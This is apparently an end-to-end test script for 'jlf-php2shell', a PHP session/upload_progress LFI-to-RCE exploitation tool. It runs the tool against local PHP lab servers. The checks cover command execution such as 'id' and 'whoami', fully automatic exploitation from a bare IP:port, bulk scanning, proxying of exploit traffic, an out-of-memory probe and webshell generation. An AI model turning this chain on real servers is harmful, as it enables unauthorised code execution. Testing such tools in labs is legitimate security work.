#!/usr/bin/env python3
"""End-to-end verification of jlf-php2shell against a REAL local PHP CLI server.

Tests the whitehat workflow requested by the owner:
  - FIRST use of the tool shows the warning and requires agreement before doing anything
    (exit 3 with 0 packets to target if declined / non-interactive without --yes)
  - after one-time consent, every subsequent scan / confirm / exploit runs with ZERO prompts
  - safe scan by default: no PHP code, no OOM
  - real PHP nonce proof and real session-file self-unlink verified by re-inclusion
  - arbitrary-length commands via base64
  - proxy applies to exploit traffic
  - HTML client report contains the Remediation / Client Handoff section

Requires PHP CLI: `php` in PATH or JLF_PHP_BIN=/path/to/php.

Note on CVE banner triage: the host PHP binary may already be patched (e.g. >= 8.2.35),
in which case its real X-Powered-By banner correctly produces cve_verdict=PATCHED.
Checks that assert cve_verdict=VULNERABLE therefore run against real PHP lab servers
started with a dedicated auto_prepend_file that sets X-Powered-By: PHP/8.2.34
(unpatched banner, last release before 8.2.35) - symmetric to patched_router.php.
All Chain A session-lfi RCE, cleanup, proxy, and consent checks run on the unmodified
real runtime banner (session-lfi is independent of the CVE patch).
"""
from __future__ import annotations

import http.server
import http.client
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import uuid
from pathlib import Path

REPO = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO))

from jlf_php2shell import __version__, consent
from jlf_php2shell.chains.base import ChainContext
from jlf_php2shell.chains.mismatch import HandlerMismatchChain
from jlf_php2shell.chains.session_lfi import SessionLFIChain
from jlf_php2shell.confirm import confirm_rce
from jlf_php2shell.http_client import HttpClient
from jlf_php2shell.netpolicy import Scope
from jlf_php2shell.runner import run_exploits
from jlf_php2shell.scan import scan_target
from jlf_php2shell.shellgen import generate_shell

LAB_WEB = REPO / "examples" / "session_test_fixtures"


class LabServer:
    def __init__(self, php: str, tmp: Path, label: str, cleanup: int,
                 router: str | None = None, extra_ini: list[str] | None = None,
                 prepend_file: str | None = None) -> None:
        self.label = label
        with socket.socket() as s:
            s.bind(("127.0.0.1", 0))
            self.port = s.getsockname()[1]
        self.dir = tmp / label
        self.sess_dir = self.dir / "sessions"
        self.sess_dir.mkdir(parents=True)
        self.log_path = self.dir / "access.log"
        self.log_fh = open(self.log_path, "w+", encoding="utf-8", buffering=1)
        cmd = [php,
               "-d", f"session.save_path={self.sess_dir}",
               "-d", "session.upload_progress.enabled=1",
               "-d", f"session.upload_progress.cleanup={cleanup}",
               "-d", "display_errors=1",
               "-d", "log_errors=0",
               "-S", f"127.0.0.1:{self.port}",
               "-t", str(LAB_WEB)]
        if prepend_file:
            cmd += ["-d", f"auto_prepend_file={prepend_file}"]
        if extra_ini:
            for ini in extra_ini:
                cmd += ["-d", ini]
        if router:
            cmd += [str(LAB_WEB / router)]
        self.proc = subprocess.Popen(cmd, stdout=self.log_fh, stderr=subprocess.STDOUT)
        self.url = f"http://127.0.0.1:{self.port}/index.php"
        deadline = time.time() + 8
        while time.time() < deadline:
            try:
                c = http.client.HTTPConnection("127.0.0.1", self.port, timeout=1)
                c.request("GET", "/index.php")
                r = c.getresponse(); r.read(); c.close()
                if r.status:
                    break
            except Exception:
                pass
            time.sleep(0.1)
        time.sleep(0.2)

    def hits(self) -> int:
        time.sleep(0.15)
        try:
            with open(self.log_path, "r", encoding="utf-8", errors="replace") as fh:
                return sum(1 for ln in fh if "[" in ln and "]" in ln)
        except FileNotFoundError:
            return 0

    def stop(self) -> None:
        if self.proc.poll() is None:
            self.proc.terminate()
            try:
                self.proc.wait(timeout=5)
            except Exception:
                self.proc.kill()
                self.proc.wait(timeout=5)
        self.log_fh.close()


def main() -> int:
    php = os.environ.get("JLF_PHP_BIN") or shutil.which("php")
    if not php:
        print("PHP CLI not found. Install php-cli or set JLF_PHP_BIN=/path/to/php", file=sys.stderr)
        return 2

    results: list[tuple[str, bool, str]] = []

    def check(name: str, ok: bool, detail: str = "") -> None:
        results.append((name, bool(ok), detail))
        print(f"[{'PASS' if ok else 'FAIL'}] {name}" + (f" - {detail}" if detail else ""), flush=True)

    import time as _t0
    start_epoch = _t0.time() - 2
    tmp_root = Path(tempfile.mkdtemp(prefix="jlf_verify_"))
    # Never touch real ~/.config during tests
    orig_config_env = os.environ.get("JLF_CONFIG_DIR")
    os.environ["JLF_CONFIG_DIR"] = str(tmp_root / "py_config")
    servers: list[LabServer] = []
    try:
        # Prepend script for deterministic unpatched version banner checks (real PHP executes
        # all scripts and upload_progress normally; only X-Powered-By banner is fixed).
        unpat_prepend = tmp_root / "unpatched_banner_prepend.php"
        unpat_prepend.write_text(
            "<?php header_remove('X-Powered-By'); header('X-Powered-By: PHP/8.2.34');\n",
            encoding="ascii")
        la = LabServer(php, tmp_root, "cleanup_off", 0)
        lb = LabServer(php, tmp_root, "cleanup_on", 1)
        lc = LabServer(php, tmp_root, "patched_hdr", 1, router="patched_router.php")
        lu = LabServer(php, tmp_root, "unpatched_banner_a", 0, prepend_file=str(unpat_prepend))
        lu2 = LabServer(php, tmp_root, "unpatched_banner_b", 1, prepend_file=str(unpat_prepend))
        servers.extend([la, lb, lc, lu, lu2])

        # 1. Safe scan - no OOM, no PHP code (against unpatched-banner lab on real PHP)
        r1 = scan_target(lu.url, allow_private=True)
        check("Safe scan detects unpatched runtime without OOM or PHP code",
              r1["cve_verdict"] == "VULNERABLE" and r1["active_oom"]["tested"] is False
              and r1["max_request_body_bytes"] < 4096 and r1["primitives"]["upload_progress_reachable"] is True,
              f"verdict={r1['cve_verdict']}, version={r1.get('version')}, max_body={r1['max_request_body_bytes']}B")

        # 2. Patched version header classified PATCHED
        r2 = scan_target(lc.url, allow_private=True)
        check("Safe scan classifies patched PHP 8.2.35 header as PATCHED",
              r2["cve_verdict"] == "PATCHED" and r2["confidence"] == "HIGH")

        # 3-5. CLI startup consent behavior in fresh user config dirs
        env_base = dict(os.environ, PYTHONPATH=str(REPO))

        def run_cli(cfg_name: str, extra_args: list[str], stdin_data: str = "") -> subprocess.CompletedProcess:
            cfg_dir = tmp_root / cfg_name
            cfg_dir.mkdir(parents=True, exist_ok=True)
            env = dict(env_base, JLF_CONFIG_DIR=str(cfg_dir))
            return subprocess.run([sys.executable, "-m", "jlf_php2shell"] + extra_args,
                                  cwd=str(REPO), env=env, input=stdin_data,
                                  capture_output=True, text=True, timeout=60)

        fresh1 = "cli_fresh_1"
        h = la.hits()
        p_no_yes = run_cli(fresh1, ["scan", "-u", la.url, "--allow-private"])
        d1 = la.hits() - h
        consent_file1 = tmp_root / fresh1 / "jlf-php2shell" / "consent.json"
        check("First startup without agreement refuses BEFORE scanning (exit 3, 0 packets)",
              p_no_yes.returncode == consent.CONSENT_EXIT_CODE and d1 == 0
              and consent.WARNING_VERSION in p_no_yes.stderr and not consent_file1.exists(),
              f"exit={p_no_yes.returncode}, new_target_requests={d1}")

        h = la.hits()
        p_exp_no_yes = run_cli(fresh1, ["exploit", "--chain", "session-lfi", "-u", la.url, "--allow-private"])
        check("First startup `exploit` without agreement also blocked with 0 packets",
              p_exp_no_yes.returncode == consent.CONSENT_EXIT_CODE and la.hits() == h)

        # First run WITH --yes: full warning shown once, saves consent, exploit runs straight away
        html1 = tmp_root / "report1.html"
        p_first_yes = run_cli(fresh1, [
            "exploit", "--chain", "session-lfi", "-u", la.url, "-c", "id",
            "--lfi-url", f"http://127.0.0.1:{la.port}/pure_lfi.php?page={{path}}",
            "--session-dir", str(la.sess_dir), "--allow-private",
            "--yes", "--json", "--html-out", str(html1),
            "--db", str(tmp_root / "cli1.db")])
        ok_first_json = False
        try:
            ok_first_json = json.loads(p_first_yes.stdout)["summary"]["confirmed"] == 1
        except Exception:
            pass
        html1_text = html1.read_text(encoding="utf-8") if html1.exists() else ""
        check("Startup with --yes shows full warning once, runs exploit with NO further prompt, HTML has Remediation",
              p_first_yes.returncode == 0 and ok_first_json and consent_file1.exists()
              and consent.WARNING_BANNER in p_first_yes.stderr
              and "Remediation &amp; Next Steps (Client Handoff)" in html1_text
              and "8.2.35" in html1_text,
              f"exit={p_first_yes.returncode}, json_ok={ok_first_json}, html_bytes={len(html1_text)}")

        # Second run on same config dir: NO --yes flag, non-interactive stdin (cannot answer prompt) -> runs immediately
        p_second = run_cli(fresh1, [
            "exploit", "--chain", "session-lfi", "-u", la.url, "-c", "id",
            "--lfi-url", f"http://127.0.0.1:{la.port}/pure_lfi.php?page={{path}}",
            "--session-dir", str(la.sess_dir), "--allow-private",
            "--json", "--db", str(tmp_root / "cli2.db")])
        ok_second = False
        try:
            ok_second = json.loads(p_second.stdout)["summary"]["confirmed"] == 1
        except Exception:
            pass
        check("After startup consent, later `exploit` runs need ZERO flags/prompts (only 1-line warning reminder)",
              p_second.returncode == 0 and ok_second and consent.WARNING_BANNER not in p_second.stderr
              and "[jlf-php2shell] Warning:" in p_second.stderr,
              f"exit={p_second.returncode}, stderr_lines={len(p_second.stderr.strip().splitlines())}")

        # Frictionless Python API - direct calls work without any setup or token
        c1 = confirm_rce(la.url, lfi_urls=[f"http://127.0.0.1:{la.port}/pure_lfi.php?page={{path}}"],
                         session_dirs=[str(la.sess_dir)], allow_private=True)
        sess_path = c1["cleanup"].get("session_file") or ""
        check("Direct Python confirm_rce(): PHP nonce verified + session file deleted + re-verified",
              c1["verdict"] == "RCE_CONFIRMED" and c1["os_shell_command_executed"] is False
              and c1["cleanup"]["verified_removed"] is True and sess_path and not os.path.exists(sess_path),
              f"attempts={c1['attempts']}, requests={c1['requests_made']}")

        c2 = confirm_rce(la.url, lfi_urls=[f"http://127.0.0.1:{la.port}/view_sess.php?page={{path}}"],
                         session_dirs=[str(la.sess_dir)], allow_private=True)
        check("confirm survives LFI page with session_start() via cookie-free trigger",
              c2["rce_confirmed"] is True and c2["cleanup"]["verified_removed"] is True)

        c_client = HttpClient(timeout=5.0, allow_private=True)
        ctx_direct = ChainContext(client=c_client, timeout=15.0)
        d_direct = SessionLFIChain(proof_only=False).execute(
            url=la.url, context=ctx_direct, command="whoami",
            lfi_urls=[f"http://127.0.0.1:{la.port}/pure_lfi.php?page={{path}}"],
            session_dirs=[str(la.sess_dir)])
        check("Direct chain plugin .execute() has NO token/grant/lock requirement",
              d_direct.rce_confirmed is True and bool(d_direct.proof) and d_direct.cleanup["verified_removed"] is True,
              f"proof={d_direct.proof!r}")

        long_cmd = 'echo jlf-calc-$((6*7)); id'
        ex = run_exploits([la.url], chain_name="session-lfi", command=long_cmd, allow_private=True,
                          chain_kwargs={"lfi_urls": [f"http://127.0.0.1:{la.port}/pure_lfi.php?page={{path}}"],
                                        "session_dirs": [str(la.sess_dir)]})
        er = ex["results"][0]
        check("exploit >14-byte command with shell arithmetic/quotes executes via base64 + verified cleanup",
              er["rce_confirmed"] is True and "jlf-calc-42" in er["proof"] and "uid=" in er["proof"]
              and er["cleanup"]["verified_removed"] is True, f"proof={er['proof']!r}")

        cb = confirm_rce(lb.url, lfi_urls=[f"http://127.0.0.1:{lb.port}/pure_lfi.php?page={{path}}"],
                         session_dirs=[str(lb.sess_dir)], allow_private=True)
        check("cleanup=On (PHP default) honestly reported NOT_CONFIRMED (no fake RCE)",
              cb["rce_confirmed"] is False and cb["status"] == "PREREQ_NOT_MET" and "cleanup=On" in cb["details"])

        client_m = HttpClient(timeout=2.0, allow_private=True)
        ctx_m = ChainContext(client=client_m, timeout=5.0)
        m0 = HandlerMismatchChain().execute(url=la.url, context=ctx_m, gadget="", proof_url="")
        m1 = HandlerMismatchChain().execute(url=la.url, context=ctx_m,
                                            gadget='O:4:"Nonexistent":0:{}',
                                            proof_url=la.url, expect_marker="ZZ" + uuid.uuid4().hex[:10])
        check("handler-mismatch never reports blind RCE and enforces gadget+proof inputs",
              m0.status == "PREREQ_NOT_MET" and m0.requests_made == 0 and m1.rce_confirmed is False)

        # Proxy applies to exploit chain traffic
        proxy_hits = {"n": 0}
        class _MiniProxy(http.server.BaseHTTPRequestHandler):
            def _fwd(self):
                from urllib.parse import urlsplit as _us
                sp = _us(self.path)
                proxy_hits["n"] += 1
                length = int(self.headers.get("Content-Length", "0"))
                body = self.rfile.read(length) if length else None
                conn = http.client.HTTPConnection(sp.hostname, sp.port, timeout=15)
                hdrs = {k: v for k, v in self.headers.items()
                        if k.lower() not in ("proxy-connection", "proxy-authorization", "connection", "host")}
                hdrs["Host"] = sp.netloc
                conn.request(self.command, sp.path + (f"?{sp.query}" if sp.query else ""), body=body, headers=hdrs)
                resp = conn.getresponse()
                data = resp.read()
                self.send_response(resp.status)
                for k, val in resp.getheaders():
                    if k.lower() not in ("transfer-encoding", "connection", "content-length"):
                        self.send_header(k, val)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)
                conn.close()
            do_GET = _fwd
            do_POST = _fwd
            def log_message(self, *a):
                pass
        proxy_srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _MiniProxy)
        threading.Thread(target=proxy_srv.serve_forever, daemon=True).start()
        try:
            ex_proxy = run_exploits(
                [la.url], command="id", proxy=f"http://127.0.0.1:{proxy_srv.server_address[1]}",
                allow_private=True,
                chain_kwargs={"lfi_urls": [f"http://127.0.0.1:{la.port}/pure_lfi.php?page={{path}}"],
                              "session_dirs": [str(la.sess_dir)]})
            check("--proxy honored by all exploit chain requests",
                  ex_proxy["results"][0]["rce_confirmed"] is True and proxy_hits["n"] >= 3,
                  f"proxy_requests={proxy_hits['n']}")
        finally:
            proxy_srv.shutdown()
            proxy_srv.server_close()

        # Active OOM opt-in runs directly without ceremony
        ld = LabServer(php, tmp_root, "oom_lab", 1, extra_ini=["memory_limit=8M", "post_max_size=64M"])
        servers.append(ld)
        ro = scan_target(ld.url, active_oom=True, oom_mb=6, timeout=10, allow_private=True)
        check("--active-oom opt-in executes directly (startup warning is the only gate)",
              ro["active_oom"]["tested"] is True and ro["active_oom"]["oom_body_bytes"] > 1_000_000,
              f"behavior={ro['active_oom']['behavior']}, body_bytes={ro['active_oom']['oom_body_bytes']}")

        # IP:port / bare-input / attack-point auto-discovery live checks
        from jlf_php2shell.scan import scan_batch
        bare_ip_port = f"127.0.0.1:{lu.port}"
        rs_ip = scan_target(bare_ip_port, allow_private=True, timeout=10, discovery=True)
        surf_ip = rs_ip.get("attack_surface") or {}
        check("CLI/library bare IP:port input auto-uses HTTP and discovers real LFI templates + endpoints",
              rs_ip["target"].startswith("http://127.0.0.1:") and rs_ip["cve_verdict"] == "VULNERABLE"
              and any("pure_lfi.php?page=" in t for t in surf_ip.get("lfi_candidates", []))
              and rs_ip["suggested_commands"]["confirm"] and rs_ip["max_request_body_bytes"] < 4096,
              f"target={rs_ip['target']}, lfi_cands={len(surf_ip.get('lfi_candidates', []))}")

        # Zero-hint target: session save_path=/tmp (one of defaults), LFI link in homepage HTML.
        # Input given ONLY as 'IP:port' (no scheme, no --lfi-url, no session-dir hint).
        le = LabServer(php, tmp_root, "auto_tmp_sess", 0,
                       extra_ini=["session.save_path=/tmp"])
        servers.append(le)
        c_auto = confirm_rce(f"127.0.0.1:{le.port}", allow_private=True, timeout=8)
        c_auto_sf = c_auto["cleanup"].get("session_file") or ""
        check("ZERO-HINT auto chain: bare 'IP:port' only -> auto scheme/writer/LFI/session-dir -> RCE_CONFIRMED + cleanup",
              c_auto["verdict"] == "RCE_CONFIRMED" and c_auto["rce_confirmed"] is True
              and c_auto.get("upload_endpoint") and c_auto.get("matched_lfi_template")
              and (not c_auto_sf or not os.path.exists(c_auto_sf)),
              f"writer={c_auto.get('upload_endpoint')}, lfi={c_auto.get('matched_lfi_template')}, session_dir={c_auto.get('session_dir')}, attempts={c_auto['attempts']}")

        # Non-session writer script (NO session_start -> NO Set-Cookie) still works as Chain A writer
        ns_writer = f"http://127.0.0.1:{la.port}/plain_no_session.php"
        c_ns = confirm_rce(la.url, lfi_urls=[f"http://127.0.0.1:{la.port}/pure_lfi.php?page={{path}}"],
                           session_dirs=[str(la.sess_dir)], upload_urls=[ns_writer],
                           allow_private=True, timeout=8)
        check("Writer endpoint WITHOUT session_start()/Set-Cookie (plain_no_session.php) succeeds via upload_progress",
              c_ns["rce_confirmed"] is True and c_ns.get("upload_endpoint") == ns_writer
              and c_ns["cleanup"]["verified_removed"] is True,
              f"upload_endpoint={c_ns.get('upload_endpoint')}, proof_match={c_ns['rce_confirmed']}")

        # Mixed bulk list: bare IP:port + full URL + bare IP:port in order, parallel
        bulk = scan_batch([bare_ip_port, lc.url, f"127.0.0.1:{lu2.port}"], threads=3,
                          allow_private=True, timeout=8, discovery=False)
        check("Bulk mixed-format list (bare IP:port + URL + IP:port) scans in parallel and keeps order",
              len(bulk) == 3 and bulk[0]["cve_verdict"] == "VULNERABLE"
              and bulk[1]["cve_verdict"] == "PATCHED" and bulk[2]["cve_verdict"] == "VULNERABLE",
              f"verdicts={[b['cve_verdict'] for b in bulk]}")

        # CLI exploit given ONLY bare IP:port with auto-discovery and /tmp default session dir
        p_cli_auto = run_cli("cli_zero_hint_cfg", [
            "exploit", "--chain", "session-lfi", "-u", f"127.0.0.1:{le.port}", "-c", "id", "--allow-private",
            "--yes", "--json", "--db", str(tmp_root / "cli_auto.db")])
        cli_auto_ok = False
        try:
            cli_auto_ok = (json.loads(p_cli_auto.stdout)["results"][0]["rce_confirmed"] is True
                           and json.loads(p_cli_auto.stdout)["results"][0]["upload_endpoint"] is not None)
        except Exception:
            pass
        check("CLI `exploit -u IP:port` zero manual LFI hints -> full auto exploit + verified cleanup",
              p_cli_auto.returncode == 0 and cli_auto_ok, f"exit={p_cli_auto.returncode}, ok={cli_auto_ok}")

        # shell-gen & multi-format reports
        sh_path = tmp_root / "proof_shell.php"
        sh_info = generate_shell(sh_path, password="CorrectHorseBatteryStaple!", ttl_hours=1)
        lint = subprocess.run([php, "-l", str(sh_path)], capture_output=True, text=True)
        check("shell-gen output lints under real PHP, stores no plaintext password",
              lint.returncode == 0 and "CorrectHorseBatteryStaple!" not in sh_path.read_text()
              and sh_info["plaintext_password_stored"] is False)

        from jlf_php2shell.report import write_json_file, write_csv_file, write_html_file
        scan_payload = {"kind": "scan", "results": [r1]}
        jp = write_json_file(tmp_root / "rep.json", scan_payload)
        cp = write_csv_file(tmp_root / "rep.csv", scan_payload, "scan")
        hp = write_html_file(tmp_root / "rep.html", "Test Report", scan_payload, "scan")
        check("JSON, CSV, and HTML client reports all written cleanly",
              json.loads(Path(jp).read_text())["kind"] == "scan"
              and "cve_verdict" in Path(cp).read_text() and "Remediation" in Path(hp).read_text())
    finally:
        if orig_config_env is None:
            os.environ.pop("JLF_CONFIG_DIR", None)
        else:
            os.environ["JLF_CONFIG_DIR"] = orig_config_env
        for s in servers:
            s.stop()
        # Clean ONLY our own test session files created during this run in /tmp (prefix jlf + 23 hex)
        import re as _re
        for f in Path("/tmp").glob("sess_jlf*"):
            try:
                if _re.fullmatch(r"sess_jlf[0-9a-f]{23}", f.name) and f.stat().st_mtime >= start_epoch:
                    f.unlink()
            except OSError:
                pass
        shutil.rmtree(tmp_root, ignore_errors=True)

    passed = sum(1 for _, ok, _ in results if ok)
    total = len(results)
    print(f"\n=== VERIFY-SESSION-LFI SUMMARY: {passed}/{total} PASSED ===")
    return 0 if passed == total else 1


if __name__ == "__main__":
    raise SystemExit(main())
